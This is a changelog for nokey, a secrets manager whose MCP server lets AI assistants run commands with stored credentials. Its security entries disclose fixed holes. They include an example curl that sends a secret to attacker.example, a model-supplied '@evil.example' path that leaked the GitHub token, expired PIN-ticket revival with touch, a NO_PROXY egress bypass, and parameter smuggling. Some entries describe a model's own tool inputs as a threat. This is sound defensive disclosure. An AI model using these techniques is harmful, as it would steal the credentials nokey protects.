- MCP `rename_secret` tool, which does the same from an AI assistant.
  It always asks the user to approve, showing both names, even when a
  policy rule says `approval: never` or a session token is in use,
  because policy rules match secret names and a rename can change which
  commands may read a secret. Requests that would fail (unknown secret,
  name already taken, invalid name) are refused before any prompt.
  Audited as `mcp:rename_secret` and `mcp:rename_secret:approval`.

### Fixed
- `nokey auth oauth refresh --provider custom` and `logout --provider
  custom` now find the token. `setup` accepted `custom` as an alias and
  stored the token as `generic`, but the other subcommands looked it up
  under `custom` and failed.
- `audit.retention_days: 0` no longer deletes the whole audit log at the
  next compaction; it now means no age limit (`max_entries` still
  applies). The README now says that old entries are pruned when the log
  is compacted (at twice `max_entries`), not continuously.
- `nokey keychain to-dedicated` now prints its one-time note about the
  "aws-vault" passphrase prompt with the default config. It was only
  shown when `keyring.name` was set explicitly.
- The `nokey keychain migrate` hint no longer counts internal entries
  such as the PIN hash, so an install with a PIN and no secrets is not
  told it has "1 existing secret(s)". The matching tip printed by
  `nokey exec` is now also hidden in dedicated-keychain mode, where
  legacy `migrate` is the wrong advice.

### Security
- MCP approval prompts now honour the user's answer. Previously any
  "accept" response granted access, even one with `approve: false`.
  Access is now granted only when the response carries `approve: true`;
  clients that accept without sending `approve: true` are denied. The
  prompt's schema now marks `approve` as required.
- `nokey exec --auth-method` can no longer weaken authentication. It
  could previously override the configured method, so `--auth-method
  none` read every secret without the PIN. The flag may now only pick a
  method that includes every factor the configured method requires
  (e.g. `pin` → `both`); a downgrade is refused with an error. With no
  `default_method`, a stored PIN or `require_auth` counts as `pin`.
- `nokey export` now authenticates with the configured method, exactly
  as `exec` does. It previously checked only for a PIN, so with
  `default_method: oauth` and no PIN it exported every secret without
  authentication, and `both` skipped the OAuth check. Because export
  puts the values into the shell, a stored PIN always gates it, even
  under `default_method: none` or `oauth`, and every export prompts for
  it: the PIN session cache is neither used nor started. The audit entry
  records the method used. An unsupported `--shell` is now rejected
  before the keyring is opened or any prompt is shown.

## [0.7.0] - 2026-11-01

### Removed
- The MCP GitHub tools (`github_api`, `github_create_issue`,
  `github_create_pr`, `github_list_issues`, `github_list_prs`,
  `github_get_file`) and the integration framework behind them. They
  duplicated what `exec` and `exec_with_secrets` already do with `gh` or
  `curl`, under the same policy, approval, redaction and audit, and all
  six were registered even when no `GITHUB_TOKEN` secret existed.
  **Breaking:** call `gh` through `exec` (for example with
  `only: GITHUB_TOKEN`) instead. Policy rules for
  `nokey:integration:github` no longer match anything and can be
  deleted.

## [0.6.6] - 2026-10-26

### Added
- `nokey update` installs the latest release. It downloads the archive
  for the current platform from GitHub, verifies it against the
  release's `checksums.txt`, and replaces the running binary; Homebrew
  installs are handed to `brew upgrade --cask nokey-ai/tap/nokey`.
  `--check` only reports whether a newer release exists. Development
  builds are not replaced unless `--force` is given.

## [0.6.5] - 2026-10-26

### Added
- `auth.biometrics_only_when_locked` (off by default) skips Touch ID
  while the dedicated keychain is already unlocked, so Touch ID is only
  asked for to unlock it rather than by every nokey process. While the
  keychain stays unlocked (until sleep, or 5 minutes after the last
  access), anything that can run nokey reads secrets without Touch ID.

### Fixed
- Upgrading nokey no longer makes macOS ask for the dedicated keychain's
  password once for every secret. Each keychain item lists the exact
  builds allowed to read it, and a binary signed with nokey's own
  certificate is identified by its code hash, which changes every
  release. When a new build first reads a secret, nokey now adds itself
  to each item's list using the passphrase stored for Touch ID unlock.
  Expect one login-keychain prompt per upgrade (for that passphrase)
  instead of one per secret. Only the build list changes: reading still
  requires a binary signed with nokey's certificate. Without Touch ID set
  up, nothing changes.

## [0.6.4] - 2026-10-25

### Fixed
- The one-time move of legacy file-backend secrets into `keyring/` no
  longer moves `audit.lock` with them. On any install without a
  `keyring/` directory, which is most macOS and Windows installs, the
  first run after an audit write moved the lock file, so two nokey
  processes could briefly lock different files, and file-backend users
  would see `audit.lock` treated as a secret.

## [0.6.3] - 2026-10-23

### Changed
- macOS release binaries are signed with a stable certificate instead of
  ad-hoc, so the login keychain keeps trusting nokey across upgrades. An
  ad-hoc signature identifies the binary by its hash, so every upgrade
  lost keychain access and macOS asked for the login password on each
  secret read until it was allowed again. Expect those prompts one last
  time after the first signed release. The code-signing identifier is
  now `com.nokey-ai.nokey`.

### Fixed
- `nokey keychain to-dedicated` checks for a leftover Touch ID item from
  another dedicated keychain before it starts, and prints the command to
  delete it. Touch ID setup stores the keychain passphrase in the login
  keychain under a fixed account, and the keyring library can neither
  find nor replace an item written for a different keychain, so the
  migration used to fail on its first secret with `The specified item
  already exists in the keychain. (-25299)`, after already writing the
  backup.

## [0.6.2] - 2026-10-23

### Security
- Build with Go 1.26.10. Go 1.26.9's `crypto/x509` still trusts
  compromised intermediate certificates (GO-2026-6809), and govulncheck
  finds it reachable from the proxy's TLS handshake.

### Changed
- The Homebrew cask strips the macOS quarantine flag with
  `postflight_steps` instead of a `postflight` block, which Homebrew 7
  deprecated and warns about on every install and upgrade.

## [0.6.1] - 2026-10-19

### Fixed
- The proxy's listening socket is closed by the time `Stop` returns.
  `Stop` relied on the HTTP server to close it, which only happens once
  the server's goroutine has started, so a `nokey exec --isolate` whose
  command exited immediately could leave the isolation proxy accepting
  connections for a moment after shutdown. It also made a CI test flaky
  on macOS.

## [0.6.0] - 2026-10-18

Security fixes, MCP exec correctness fixes, and additive MCP and CLI
features. No configuration changes are needed to upgrade, but two
changes are visible:

- PIN session tickets issued by an older version no longer validate,
  so expect one PIN prompt after upgrading.
- A token's `for` scope is now enforced. Tokens minted with the default
  `*`, including auto-minted session tokens, are unaffected; a token
  minted `for: gh` no longer works with the `github_*` MCP tools — mint
  it `for: nokey:integration:github` or `*` instead.

### Security
- PIN session tickets can no longer be revived by changing their mod
  time. Expiry came only from the ticket file's mtime and the HMAC
  covered only the random token, so `touch ~/.config/nokey/session_ticket`
  brought an expired ticket back to life — and `touch -t` with a future
  date made it never expire — after which `nokey exec` read every secret
  with no PIN prompt. The HMAC now also covers the issue time, which is
  stamped onto the file as its mtime, so any change to the mtime breaks
  the signature. Tickets dated more than 60s in the future, symlinks,
  non-regular files, and files readable or writable by group or other
  are rejected, and an expired ticket is deleted. Tickets are written to
  a fresh 0600 temp file and renamed into place, so an existing file or
  symlink at the ticket path is replaced rather than written through.
  The path and the two-line format are unchanged, but tickets issued by
  an older version no longer validate: expect one PIN prompt after
  upgrading.
- `nokey exec --isolate` no longer lets an inherited `NO_PROXY` bypass
  the egress filter. The isolation env set `http_proxy`/`https_proxy`
  but passed the parent's `NO_PROXY`/`no_proxy` through untouched, so
  with `NO_PROXY=*` in the environment (common in corporate and CI
  setups) proxy-aware clients connected to every host directly and
  nothing was blocked. Both are now cleared for the child, and
  `ALL_PROXY`/`all_proxy` point at the isolation proxy instead of any
  inherited value. Requests to localhost and internal hosts now go
  through the proxy too, and are blocked unless a rule matches them.
  Proxy variables are advisory, so a client that ignores them is still
  not filtered.
- A corrupted or planted PIN hash can no longer crash or exhaust
  memory in nokey. The Argon2id parameters are read back from the stored
  hash and were passed to `argon2.IDKey` unchecked: `t=0` or `p=0`
  panics inside x/crypto, and a large `m` allocates that much memory
  before the PIN is ever compared. The version must now be 19, time and
  threads 1-16, memory between 8 KiB per thread and 1 GB, the salt at
  least 8 bytes and the hash at least 16; anything else is an error.
  Hashes nokey writes (`m=65536,t=3,p=2`) are well inside these bounds.
- Deleting `policies.yaml` no longer switches a running MCP server to
  allow-all on the very next request. The policy store dropped to no
  policy the first time it found the file missing, so an editor that
  deletes and rewrites the file opened a window in which every command
  was allowed. The file now has to stay missing for two seconds before
  the policy is dropped, and the drop is announced on stderr.
- Redaction now catches a secret embedded in a larger base64 value. The
  password in `curl -u user:${{NOKEY:PASS}}` sits after `user:` inside
  the `Authorization: Basic` header, usually at an offset that is not a
  multiple of three bytes, so none of its whole-value encodings appear
  and it reached the output intact. For each base64 alphabet and each
  of the three possible offsets, the characters that depend on the
  secret alone are now matched too; at most a character or two either
  side, which mix in bits of the neighbouring bytes, survive. The
  `url.PathEscape` form and the JSON-escaped forms, with and without
  HTML escaping, are matched as well. Labels are unchanged.
- Streamed redaction now produces exactly what redacting the whole
  output at once would. The reader replaced a match as soon as it
  completed, even when a longer form of the same secret was still
  arriving, so the unpadded base64 of a secret could win over the padded
  form and let its trailing characters through. The held-back tail is
  now kept unredacted and the split point moves back past any complete
  match that runs across it, and a fuzz test checks the invariant over
  random read boundaries. When two secrets share a value, the label is
  now always the alphabetically first name instead of depending on map
  order. The holdback stays within twice the longest pattern even in a
  long run of a periodic secret such as `aaaaaaaaaaaa`; only when such
  secrets also overlap each other can the labels chosen there differ.
  With several overlapping periodic secrets, fragments shorter than a
  secret can still be left unredacted there, as they could before.
- Build with Go 1.26.9. Go 1.26.7 has known vulnerabilities in
  `net/http`, `net/textproto`, `crypto/tls` and `html/template`
  (GO-2026-6599 through GO-2026-6617), and govulncheck finds them
  reachable from the proxy, OAuth and 1Password Connect code paths.
- A token's `for` scope is now enforced. `mint_token` has always accepted
  `for` ("Command pattern this token is for") and `list_tokens` shows it,
  but nothing ever checked it: a token minted `for: gh` was accepted by
  `exec` and `exec_with_secrets` for any command, and by the GitHub
  integration tools. The pattern is now matched against the command's
  base name the same way policy rules are, and a mismatch is rejected
  with `token invalid: wrong_command`, naming the token's pattern and
  the command, without consuming a use. Tokens minted with the default
  `*`, including auto-minted session tokens, behave exactly as before.
  **Behaviour change for scoped tokens:** the GitHub integration tools
  are checked as `nokey:integration:github`, so a token minted
  `for: gh` that used to work with `github_api` and the other `github_*`
  tools is now refused. Mint it `for: nokey:integration:github` (or
  `*`) instead.
- Approval prompts now show what is being approved, not just a command
  name. `exec` and `exec_with_secrets` list the arguments (quoted, with
  `${{NOKEY:…}}` placeholders shown unresolved, capped at 512 bytes with
  a note of how many bytes and arguments were cut), so
  `curl https://attacker.example -H "X: ${{NOKEY:KEY}}"` no longer reads
  as a plain "curl wants KEY". `mint_token` shows the requested `for`,
  TTL and max uses, the auto-minted session token is described as
  "unlimited uses, 1h, any command", and integration tools show the
  request method, path and body. Every model-supplied value in a prompt is
  quoted and capped, so a newline in it can't forge a line of the
  prompt.
- `mint_token` validates the TTL, `max_uses`, the `for` pattern and that
  every named secret exists before prompting, and `exec_with_secrets`
  checks its placeholder secrets exist before prompting, so the user is
  never asked to approve a request that is going to fail.
- `revoke_token` records a short SHA-256 fingerprint of the token ID in
  the audit log instead of the ID itself.

### Added
- `nokey mcp serve` sends server instructions at initialize: call
  `list_secrets` first, prefer `exec_with_secrets` placeholders over
  `exec`'s environment injection, how approval prompts and `mint_token`
  fit in, and the policy command name the GitHub tools are checked
  against.
- The MCP server recovers from a panic in a tool handler and returns it
  as an error for that call, instead of exiting and dropping the
  session.
- `exec` and `exec_with_secrets` take four optional parameters: `cwd`
  (an absolute, existing directory to run in; the command must then be
  a bare name or an absolute path), `stdin` (text fed to the command,
  which otherwise still gets none), `env` (extra non-secret variables;
  stored secret names are rejected, since their values would not be
  redacted, as are variables that change what code a program loads or
  runs, such as `PATH`, `LD_*`, `DYLD_*`, `BASH_ENV`, `NODE_OPTIONS`,
  `PYTHON*` and `GIT_SSH*`) and `separate_stderr` (stderr returned after
  stdout under a `[stderr]` line, each stream redacted separately and
  given half of the 1 MiB output limit). When any of them is set, the approval prompt shows the
  cwd, the env entries and a preview of stdin. Leaving them out runs
  exactly as before.
- `exec` and `exec_with_secrets` declare an output schema and return
  structured content next to their unchanged text: `output`, `stderr`
  (when split), `exit_code`, `timed_out`, `truncated`, `original_bytes`
  and `secrets_injected`. Clients that read structured results no longer
  have to parse the `[exit code: N]` prefix or guess whether output was
  cut.
- `github_list_issues` and `github_list_prs` take an optional `page`, so
  results past the first page are reachable without falling back to
  `github_api`. `github_get_file` takes an optional `raw` that returns
  the file's contents directly instead of JSON metadata with
  base64-encoded content.
- `nokey import --dry-run FILE` parses the file and lists the secret
  names it would import, flagging any the keyring would reject, without
  opening the keyring or writing anything.
- `nokey export --only A,B` and `--except A,B` limit which secrets the
  snippet sets, with the same semantics as `nokey exec`. Only the
  selected values are read from the keyring, so unselected items cost no
  access prompts, and an unknown name fails before the PIN prompt.
- `nokey doctor` runs the `status` checks, prints a fix-it hint for each
  problem, and exits non-zero when any check fails (a broken config or
  policy file, an unreachable keyring). A missing PIN or disabled audit
  log is a warning and does not fail. It also catches unknown keys in
  `policies.yaml`, which the runtime silently ignores.
- `nokey status` (and `--json`) also reports `audit_enabled`,
  `auth_method`, `config_dir`, `ca_present` and `version`. Existing
  fields are unchanged.
- `nokey audit list --json` prints `{"entries": [...], "count": N}`
  using the same entry fields as `audit export --format json`.
- `nokey config validate --json` checks both `config.yaml` and
  `policies.yaml` and prints `{"config": {...}, "policy": {...}}` with
  `path`, `found`, `valid` and `error` for each. It still exits 1 if
  either file is invalid.
- Shell completion suggests values for `export --shell`,
  `exec --auth-method`, `audit export --format`, `audit list/export
  --operation` and `auth oauth setup/refresh/logout --provider`. Secret
  names are not completed on purpose: listing them opens the keyring,
  which can raise an unlock dialog on every Tab press. For the same
  reason completion requests no longer run the macOS keychain migration
  hint, which opened the keyring on every Tab press.

### Changed
- Every MCP tool now has a title and annotation hints that match what it
  does. mcp-go defaults a tool with no annotations to destructive and
  open-world, so clients showed all six GitHub tools, `mint_token` and
  the proxy tools as destructive, and `list_secrets`/`list_tokens` as
  reaching the outside world. The read-only GitHub tools are now marked
  read-only, the create tools and `mint_token` non-destructive, the proxy
  tools and `revoke_token` idempotent, and only `exec`,
  `exec_with_secrets` and `github_api` keep the destructive default.
- `nokey status` validates `config.yaml` strictly, so a file with an
  unknown (for example misspelled) key is now reported as
  `config: error: ...` rather than `valid`, even though the rest of
  nokey still loads it leniently. Run `nokey config validate` to see the
  offending key.
- Redaction no longer copies the output once per pattern. Each
  secret's patterns are converted to bytes once, a pattern is replaced
  only when it is present, and the redacting reader reuses its read
  buffer. On a 64 KiB chunk with four secrets this goes from 2.4 MB and
  65 allocations to none, and runs about 1.8x faster.
- MCP errors now say how to get past them. A policy denial from `exec`,
  `exec_with_secrets` or a GitHub tool is followed by the rule the user
  could add and the path of `policies.yaml`; the token-required error
  names the `mint_token` secrets and `for` value to use; and the
  only/except conflict no longer refers to `--only`/`--except` flags
  that MCP callers don't have. Each message still starts with the same
  words (`policy denied:`, `token required by policy`, `cannot use
  both`), and policy denials are audited as before.
- The policy command name the MCP GitHub tools are checked under,
  `nokey:integration:github`, is now documented in the README, the
  `nokey init` starter policy and `examples/policies.yaml` (as a
  commented-out rule, so new policies behave as before). Until now it
  appeared only in the roadmap, so any `policies.yaml` quietly disabled
  the GitHub tools.
- The README's MCP setup and `nokey mcp --help` now use
  `claude mcp add` / `.mcp.json` instead of the
  `~/.claude/claude_code_config.json` file current Claude Code no longer
  reads, and the help describes the policy, approval and token gates
  rather than only the keyring ACL.

### Fixed
- `nokey proxy` and `--isolate` shutdown can no longer hang. A client
  that sent `CONNECT` and then never started the TLS handshake left
  `Stop` waiting forever, because the tunnel was only registered for
  force-close after the handshake, and a request stuck on a silent
  upstream held it the same way. Tunnels are now registered as soon as
  they are hijacked, the handshake must finish within 10s, idle tunnels
  close after 120s, and `Stop` cancels upstream requests still in
  flight.
- Cached per-host certificates are regenerated when they are within an
  hour of their 24h expiry; a long-running proxy used to keep serving
  them after they expired. The cache is also capped at 1024 hosts.
- The proxy CA is only generated when neither `ca/ca-cert.pem` nor
  `ca/ca-key.pem` exists. A read error or a single missing file used to
  silently replace the CA, invalidating a cert you may have trusted;
  it is now reported with instructions instead. The exception is a key
  with no cert, left by a crash mid-creation: no cert was ever written,
  so nothing can trust it, and it is replaced once it is a few seconds
  old. New CA files are written atomically (or, on filesystems without
  hard links, with an exclusive create), concurrent first runs agree on
  one CA, a key that does not match the cert or a non-CA cert is
  rejected, and a CA key readable by other users triggers a warning.
- `nokey exec` now wipes the secrets map and stops the `--isolate`
  proxy before exiting with the child's exit code. Both were left to
  deferred calls, which `os.Exit` skips.
- `nokey exec --redact` no longer hangs after the child exits on an
  interactive terminal. The stdin forwarder was waited on during
  teardown, but it sits blocked reading the terminal, so `nokey` only
  returned after the next keystroke.
- OAuth token validation now honours its context. `ValidateToken` for
  the GitHub and generic providers fetched user info with `client.Get`,
  which ignores the caller's context, so cancelling or giving it a
  deadline had no effect. Today's callers pass `context.Background()`,
  so behaviour is unchanged until one sets a deadline.
- A keyring backend that wraps `ErrKeyNotFound` is now reported as a
  missing secret instead of a generic retrieval or delete failure.
- Concurrent nokey processes no longer fork the audit log's hash chain.
  The append was serialized only within one process, but the CLI, the
  proxy and the MCP server all record: two processes could read the same
  chain head and each link a new entry to it, which `nokey audit` then
  reported as a chain break or possible tampering, and a compaction
  renaming the log under another process's append dropped that entry.
  Every load, append, compaction and clear now holds an advisory lock on
  `audit.lock` in the audit directory (`flock` on Unix, `LockFileEx` on
  Windows). The chain head is also written through a uniquely named temp
  file instead of a fixed `chain_head.json.tmp`, which concurrent writers
  renamed out from under each other. With six processes appending 25
  entries each, one run previously kept 65 of 150 entries and reported
  chain breaks throughout. The log and chain head formats are unchanged.
  Reading the log takes the lock without creating anything it cannot:
  on a read-only audit directory it runs unlocked as before, and it
  never creates the directory. The encryption key is fetched before the
  lock is taken, so a pending Keychain prompt in one process does not
  stall the others. Temp files left by a writer that died mid-save are
  removed.
  That includes the fixed `chain_head.json.tmp` an older nokey uses, so
  an older version still running alongside can have its save fail.
- `exec` no longer drops its arguments. The tool schema declares `args`
  as a string holding a JSON array, which is what schema-following
  clients send, but the handler only read a native array and treated a
  string as no arguments at all, so `{"command": "echo", "args":
  "[\"hi\"]"}` ran a bare `echo`. Both exec tools now accept either
  form and reject a string that isn't a JSON array of strings.
- MCP exec timeouts are reported as timeouts, and actually end the run.
  A child killed at the deadline surfaces as an exit error, so the
  "timed out" branch was unreachable and a timeout came back as
  `[exit code: -1]`. Worse, a background process that inherited the
  output pipe (`sh -c "server & …"`) kept the read open after the kill,
  so the call blocked until that process exited, regardless of
  `timeout_seconds`. Commands now run in their own process group, which
  is killed as a whole at the deadline (on Windows the direct child is
  killed and the wait is bounded), and the result is an error with the
  same `command timed out after N seconds` message followed by whatever
  output was produced, redacted. A command that exits normally but
  leaves a background process holding its output returns its output and
  exit code once the two-second wait for that process runs out. A
  `timeout_seconds` above 300 now says it was clamped.
- MCP exec no longer buffers unbounded output. The whole of a command's
  output was held in memory and only cut to 1 MiB afterwards, so a
  chatty or hostile command could grow the long-lived `nokey mcp serve`
  process without limit. Output is now capped as it arrives, just past
  1 MiB so a secret straddling the limit is still redacted whole, and
  the raw buffer is zeroed once redacted. Output under the limit is
  returned byte-for-byte as before; longer output is still a redacted
  prefix ending in `[output truncated]`, though when redaction shortens
  it the prefix can now be shorter than 1 MiB.
- When an MCP `exec` command times out or can't be started, the audit
  entry now names the secrets that were injected, as `exec_with_secrets`
  and every successful run already did, instead of recording `all`.
- Parallel MCP tool calls no longer race on the handler's session state.
  mcp-go runs tool calls on a pool of five workers, but the proxy handle
  and the auto-minted session token were unguarded fields. A burst of
  `exec` calls with `auth.auto_mint_token` on raised one approval prompt
  per call and minted a session token for each, and two concurrent
  `start_proxy` calls could both start a proxy, orphaning one that kept
  listening with secrets loaded and that `stop_proxy` could no longer
  reach. `start_proxy`/`stop_proxy` are now serialised, and concurrent
  calls wait for a pending auto-mint and share its outcome. Waiting is
  bounded by each call's own context, and an auto-mint prompt left
  unanswered is abandoned after three minutes.
- `nokey status` reports config errors. It used to print `valid` whenever
  the process started, because a broken `config.yaml` was replaced with
  defaults before `status` ever looked at it. It now re-reads the file
  strictly, so parse errors and unknown keys show up. The exit code is
  still 0; use `nokey doctor` for a failing check.
- `nokey export` prints variables in sorted order instead of Go's random
  map order, so its output is stable between runs and diffable.
- `nokey export --shell fish` escapes backslashes. Inside fish single
  quotes `\\` and `\'` are escape sequences, so a value ending in `\`
  swallowed the closing quote and broke the whole snippet. Values are
  now quoted with `\\` and `\'`.
- README: the `status --json` and `list --json` examples now match the
  real output (`list --json` is an object with `secrets` and `count`,
  not a bare array), and the project tree includes `internal/mcpserver`
  and `internal/integration`.
- `nokey import` accepts shell-style `export KEY=VALUE` lines instead of
  rejecting them as invalid secret names, and writes secrets in sorted
  order so a partial failure is reproducible.

## [0.5.3] - 2026-08-31

Security release. Every item below closes a hole that was reachable in
v0.5.0; there are no new features and no configuration changes are
required to pick them up.

The v0.5.1 and v0.5.2 tags carry the same content but published nothing.
Both release runs died before any artifact was built — v0.5.1 on
Homebrew's new refusal to load formulae from an untrusted tap, v0.5.2 on
a GoReleaser version that required a newer Go than the runner had. No
artifacts were ever attached to either tag, and tags here are immutable,
so the fixed pipeline ships under v0.5.3. Nothing to do if you saw
either tag — there was never anything to install. The release path is
now exercisable as a dry run, so the next failure of this kind costs a
workflow run rather than a version number.

### Security
- PIN brute-force backoff is now actually enforced. The exponential
  backoff (3 failures, then 1s doubling to a 60s cap) has existed and
  been unit-tested since it was written, but nothing ever supplied it
  with a store: `defaultBackoffStore()` returned nil and every call site
  in `Authenticate` was guarded by `if bs := backoffStoreFn(); bs != nil`,
  so in shipped binaries the check, the failure counter, and the reset
  were all no-ops. Wrong PINs could be tried back-to-back at full speed.
  `internal/keyring` now registers each opened `Store` via the new
  `auth.SetBackoffStore`, so any process that can reach a PIN hash also
  persists failures — under `__nokey_auth_failures__`, which is hidden
  from `nokey list` and from backups like the other internal keys.
  Counters survive across CLI invocations, so re-running nokey no longer
  resets the limiter.
- The proxy now refuses to listen anywhere but loopback. `Server.Start`
  took its address verbatim, so `nokey proxy start --addr 0.0.0.0:9999`
  — or, worse, an MCP `start_proxy {"addr": "0.0.0.0:9999"}` call, where
  the address comes straight from the model — published a listener that
  injects your secrets into any request matching a proxy rule. Anyone
  who could reach the port could spend your credentials without ever
  seeing them. Rejected now: the unspecified address in all its spellings
  (`:9999`, `0.0.0.0`, `[::]`), routable literals, IPv4-mapped IPv6 forms
  such as `[::ffff:0.0.0.0]`, and hostnames other than `localhost`. The
  bound address is re-checked after `net.Listen` so a `localhost` that
  resolves somewhere unexpected is caught too. Both entry points validate
  before opening the keyring, so a refused address no longer costs a
  keychain unlock or pulls proxy secrets into memory first.
- Integration requests can no longer be retargeted at another host.
  `apiclient.Do` built its URL as `baseURL + path`, and `github_api`
  takes that path straight from the model, so a path of
  `@evil.example/steal` produced
  `https://api.github.com@evil.example/steal` — which parses as host
  `evil.example` with `api.github.com` demoted to userinfo. The request
  went to the attacker carrying the injected
  `Authorization: Bearer <GITHUB_TOKEN>`, handing over the very
  credential the integration exists to keep out of the model's reach.
  Paths are now parsed as a relative reference and resolved against the
  base URL, and the result is rejected unless its scheme and host still
  match the integration's own.
- GitHub tool parameters are URL-escaped instead of concatenated.
  `buildQuery` built `key=value` pairs by hand, so a `state` of
  `open&per_page=100` smuggled in a second parameter; it now goes
  through `url.Values`. Path parameters are escaped per segment, so an
  `owner`, `repo`, or file path containing `/`, `?`, or `#` stays one
  segment instead of reaching a different endpoint. `github_get_file`
  additionally refuses `.` and `..` segments, which address an API
  endpoint rather than a file in the repository.
- The OAuth callback endpoint now answers exactly one request. It kept
  listening after the authorization code arrived, and the caller only
  shut it down once the token exchange, validation, and two keyring
  writes had finished — a window that includes a Touch ID prompt. The
  endpoint is on loopback, reachable by any local process including the
  AI assistant, and the CSRF state is printed to the terminal as part of
  the authorization URL, so a second callback carrying an attacker's
  authorization code was accepted and queued. nokey would have exchanged
  and stored it, leaving the user authenticated as someone else. Later
  callbacks now get 410 Gone, and the port closes as soon as the first
  response is written.
- Callback channel sends no longer block. `codeChan` and `errChan` hold
  one value each, so repeated callbacks stranded a request goroutine per
  send until the 10s write timeout.
- Response bodies read from remote peers are bounded. `io.ReadAll` on an
  integration response or an OAuth provider's reply read whatever the
  peer chose to send. Integration responses cap at 10 MiB and report an
  error rather than returning a truncated body a caller would mistake
  for the whole response; OAuth error bodies truncate at 1 MiB, and the
  user-info decode — unbounded because a streaming `json.Decoder` reads
  as far as the value goes — now runs over a limited reader.
- `--redact` now catches secrets that straddle a read boundary.
  Redaction ran independently on each chunk read from the PTY, so a
  secret delivered in two pieces — the tail of one read and the head of
  the next — matched neither half and reached the terminal in the clear.
  Any child that writes a secret in separate `write` calls, or writes
  one large enough to be split, hit this. A regression test splitting a
  24-character secret at every offset leaked it at 27 of 37 positions
  before the fix.
  The reader now carries a holdback between reads. Rather than always
  withholding a fixed-size tail, it withholds only a tail that could
  actually open a secret or one of its encoded variants, so ordinary
  output — notably an interactive prompt with no trailing newline — is
  still passed through immediately instead of waiting for the next
  write. The holdback is flushed when the stream ends.
- The redacting reader's buffers are zeroed when the stream is done. The
  holdback is by construction a fragment of a secret.
- Pin the Go toolchain to go1.26.7. `govulncheck` reported nine standard
  library vulnerabilities on paths this code calls — post-handshake
  message handling in `crypto/tls` reached from the proxy, the
  `html/template` Javascript-context fix reached from the OAuth callback
  page, quadratic `resolvePath` in `net/url` reached from every
  integration request, and six more — all fixed in go1.26.4 or go1.26.6.
  The toolchain was pinned to go1.26.3, so v0.5.0 binaries carried them.
  Reachable vulnerabilities: nine before, zero after.
- Bump `golang.org/x/crypto` to v0.52.0, clearing thirteen advisories.
  None were reachable: they live in `ssh` and `acme`, while nokey uses
  `argon2` and `nacl/secretbox`.

### Changed
- `nokey proxy start --addr` and the MCP `start_proxy` tool now reject
  non-loopback addresses. If you were binding the proxy to `0.0.0.0` or
  a LAN address, that no longer works — deliberately, since it exposed
  your credentials to anyone who could reach the port. Bind to loopback
  and reach it from another host through an SSH tunnel instead.

### Fixed
- CI runs again. Every run since June failed at startup because the org
  permits only GitHub-owned and Marketplace-verified actions and
  `golangci/golangci-lint-action` is neither; a startup failure takes
  down the whole run, so build, test and vet stopped executing too and
  v0.5.0 was released without CI ever having run against it. The linter
  and GoReleaser are now installed directly and pinned. `release.yml`
  had the same exposure through `goreleaser-action`, where a tag would
  have failed at startup and published nothing.
- CI additionally runs the suite on macOS, where the keychain code lives
  and had never been compiled in CI, under `-race`, and with
  `govulncheck`.

## [0.5.0] - 2026-05-25

### Added
- Opt-in dedicated-keychain mode on macOS. Setting `keyring.dedicated: true`
  in `config.yaml` stores secrets in `~/Library/Keychains/nokey.keychain-db`
  instead of the login keychain, which lets Touch ID actually gate the
  keychain. The login-keychain ignored `UseBiometrics` because
  byteness/keyring only wires Touch ID for named keychain files. Combined
  with ad-hoc-signed local builds (whose code-signing identity changes on
  every `make build`, invalidating the per-item ACL), users were getting
  a macOS password prompt on every launch. With a dedicated keychain,
  Touch ID unlocks the keychain once per nokey process.
- `nokey keychain backup --out FILE [--password-stdin]` — write an
  Argon2id + NaCl-secretbox encrypted snapshot of every user secret.
  PIN-gated when a PIN is configured. Internal `__nokey_` entries are
  skipped so a backup is never a vector for swapping the PIN hash. The
  passphrase is prompted on the terminal; pass `--password-stdin` to
  pipe it from another process. The passphrase is never accepted as a
  CLI argument because argv leaks to the process table on macOS.
- `nokey keychain restore --in FILE [--password-stdin] [--dry-run]` —
  restore secrets from a snapshot. Skips secrets that already exist with
  the same value; aborts atomically (writes nothing) if any secret
  exists with a different value, so an in-place value is never silently
  clobbered.
- `nokey keychain to-dedicated [--no-backup] [--yes]` — migrate from the
  login keychain into the dedicated keychain. PIN-gated; writes a
  mandatory encrypted backup under
  `~/.config/nokey/backups/v0.5.0-pre-migration-<timestamp>.enc` first;
  refuses atomically on any destination value conflict and prints the
  exact `security delete-generic-password ...` commands to resolve it;
  roundtrip-verifies every written value before stamping the
  `__nokey_migrated_to_dedicated__` sentinel, so a crash mid-migration
  is safe to retry.
- `nokey keychain from-dedicated [--yes]` — roll the migration back into
  the login keychain. Refuses to run without the sentinel so it cannot
  quietly do nothing on a never-migrated install. Same atomic-conflict
  semantics as `to-dedicated`; on success cleans up the orphan
  `nokey/com.nokey.biometrics` Touch ID stash and prints the
  `security delete-keychain` invocation if you want to remove the
  dedicated file too.
- `nokey keychain prune-orphan [--dry-run]` — detect and remove the
  Touch ID passphrase stash that byteness/keyring writes under
  `nokey/com.nokey.biometrics` in the login keychain when the dedicated
  keychain file has been deleted out from under nokey.
- `keyring.dedicated` (bool, default false) and `keyring.name` (string,
  default `"nokey"`) config keys controlling the new mode.
- First-time `to-dedicated` prints a nokey-flavored heads-up before the
  upstream byteness/keyring "aws-vault" passphrase prompt fires. The
  upstream string is hardcoded in the library; the banner clarifies
  that the misnamed prompt is in fact the nokey dedicated-keychain
  passphrase. Banner fires only when the dedicated keychain file does
  not yet exist (one-time setup).

### Fixed
- `checkKeychainMigrationHint` no longer suggests the legacy
  `nokey keychain migrate` command when `keyring.dedicated: true` is
  enabled or when the `__nokey_migrated_to_dedicated__` sentinel is
  present. Users on the new dedicated-keychain mode shouldn't see a
  hint for a command that doesn't apply to them.
- Test runs no longer hang for the macOS Security framework timeout
  when the per-binary ACL cache has expired. `rootCmd.PersistentPreRun`
  calls `checkKeychainMigrationHint`, which reaches the real login
  keychain via cgo `SecItemCopyMatching` through `getKeyring()`. Tests
  that drove `rootCmd.Execute()` without a `withTestKeyring` seam
  (`TestCompletionBash` and friends) hung waiting on a UI dialog that
  has no surface inside `go test`. `TestMain` now installs a no-op
  `getKeyring` stub; tests that need a real keyring still override it
  via `withTestKeyring`. The latent hang had shipped since v0.2.0 — it
  was invisible whenever the ACL was already cached (which is most of
  the time during a full suite run) and reproduced deterministically
  after roughly 5 minutes of idle.

### Changed
- Nothing breaking for default users. The dedicated keychain is opt-in;
  on existing installs nokey continues to use the macOS login keychain
  unchanged. v0.5.0 is safe to upgrade with no action required.

### Upgrade guide

Default users have nothing to do — the new keychain mode is opt-in for
v0.5.0. If your local nokey build prompts for a Keychain password every
launch (typically after `make build` produces a new ad-hoc-signed
binary), opt in once:

```bash
